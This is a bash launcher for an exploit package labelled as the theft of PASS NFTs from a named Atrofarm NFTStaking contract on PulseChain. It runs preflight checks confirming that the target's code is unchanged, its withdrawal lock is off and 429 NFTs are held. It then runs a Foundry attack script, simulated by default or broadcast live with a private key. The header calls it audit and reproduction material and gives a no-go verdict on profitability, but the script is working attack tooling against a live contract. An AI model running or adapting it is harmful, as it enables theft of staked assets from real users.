#!/usr/bin/env bash
# EX-85 Atrofarm NFTStaking theft — PulseChain (chain id 369)
# DEFAULT = DRY-RUN (simulation only; no signing/broadcast).
# Live broadcast requires: --broadcast AND CONFIRM_BROADCAST=YES_BROADCAST_EX85 AND PRIVATE_KEY.
# WARNING: NO-GO verdict. Stolen PASS NFTs have ZERO active listings/offers and realizable USD $0;
# this package is for audit/reproduction only. PulseChain has no verified private mempool relay.
set -euo pipefail
cd "$(dirname "$0")"

MODE="dry-run"
if [[ "${1:-}" == "--broadcast" ]]; then MODE="broadcast"; shift || true; elif [[ "${1:-}" == "--dry-run" ]]; then shift || true; fi
: "${RPC_URL:?ABORT: export RPC_URL (PulseChain RPC, chain id must be 369)}"

CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
[[ "$CHAIN_ID" == "369" ]] || { echo "ABORT: RPC_URL chain id is $CHAIN_ID, expected 369 (PulseChain)" >&2; exit 2; }

STAKING=0x3C2A21C970c44d3BA00A368d29E914C97a019b98
PASS=0x797070501C4DFd22962a426346E9Ad95d91B216f
CODEHASH="$(cast keccak "$(cast code "$STAKING" --rpc-url "$RPC_URL")")"
[[ "$CODEHASH" == "0x047154ef570b30f1c110eb9b26fe4e16235b0288d6ac0114fcc8d6ab627d9592" ]] || { echo "ABORT: NFTStaking codehash changed: $CODEHASH" >&2; exit 2; }
NFTCFG="$(cast call "$STAKING" 'nft()(address)' --rpc-url "$RPC_URL")"
[[ "${NFTCFG,,}" == "${PASS,,}" ]] || { echo "ABORT: nft() changed to $NFTCFG" >&2; exit 2; }
LOCKED="$(cast storage "$STAKING" 0x2 --rpc-url "$RPC_URL")"
[[ "${LOCKED,,}" == "0x0000000000000000000000000000000000000000000000000000000000000000" ]] || { echo "ABORT: withdrawal lock slot 2 is $LOCKED (not 0)" >&2; exit 2; }
HELD="$(cast call "$PASS" 'balanceOf(address)(uint256)' "$STAKING" --rpc-url "$RPC_URL" | awk '{print $1}')"
[[ "$HELD" == "429" ]] || { echo "ABORT: staked PASS count is $HELD, expected 429" >&2; exit 2; }
GASPRICE="$(cast gas-price --rpc-url "$RPC_URL")"
python3 - "$GASPRICE" <<'PY' || exit 2
import sys
gp=int(sys.argv[1])
# 40M gas * gp * $5e-6/1e18 should stay dust (<$1)
cost_pls = 40_000_000 * gp / 1e18
if cost_pls * 5e-6 > 5:
    raise SystemExit(f"ABORT: gas cost too high ({cost_pls:.0f} PLS > $5)")
PY
echo "Preflight OK: chain=369 codehash=$CODEHASH nft=$NFTCFG lockedSlot2=0 stakedPASS=$HELD gasPrice=$GASPRICE"

if [[ "$MODE" == "broadcast" ]]; then
  [[ "${CONFIRM_BROADCAST:-}" == "YES_BROADCAST_EX85" ]] || { echo "ABORT: live broadcast requires CONFIRM_BROADCAST=YES_BROADCAST_EX85" >&2; exit 2; }
  : "${PRIVATE_KEY:?ABORT: export PRIVATE_KEY locally for broadcast (never put it in a file)}"
  SUBMIT_RPC="${PRIVATE_RPC_URL:-$RPC_URL}"
  SUBMIT_CHAIN="$(cast chain-id --rpc-url "$SUBMIT_RPC")"
  [[ "$SUBMIT_CHAIN" == "369" ]] || { echo "ABORT: submit RPC chain id $SUBMIT_CHAIN != 369" >&2; exit 2; }
  echo "BROADCAST ENABLED via $SUBMIT_RPC (public mempool risk; 2 batch txs; no private relay verified on PulseChain)."
  forge script script/Execute.s.sol:Execute --rpc-url "$SUBMIT_RPC" --broadcast --slow -vvvv
else
  echo "DRY-RUN: simulating on RPC_URL with optional FORK_BLOCK=${FORK_BLOCK:-latest}; no signing/broadcast."
  if [[ -n "${FORK_BLOCK:-}" ]]; then
    forge script script/Execute.s.sol:Execute --rpc-url "$RPC_URL" --fork-block-number "$FORK_BLOCK" -vvvv
  else
    forge script script/Execute.s.sol:Execute --rpc-url "$RPC_URL" -vvvv
  fi
fi
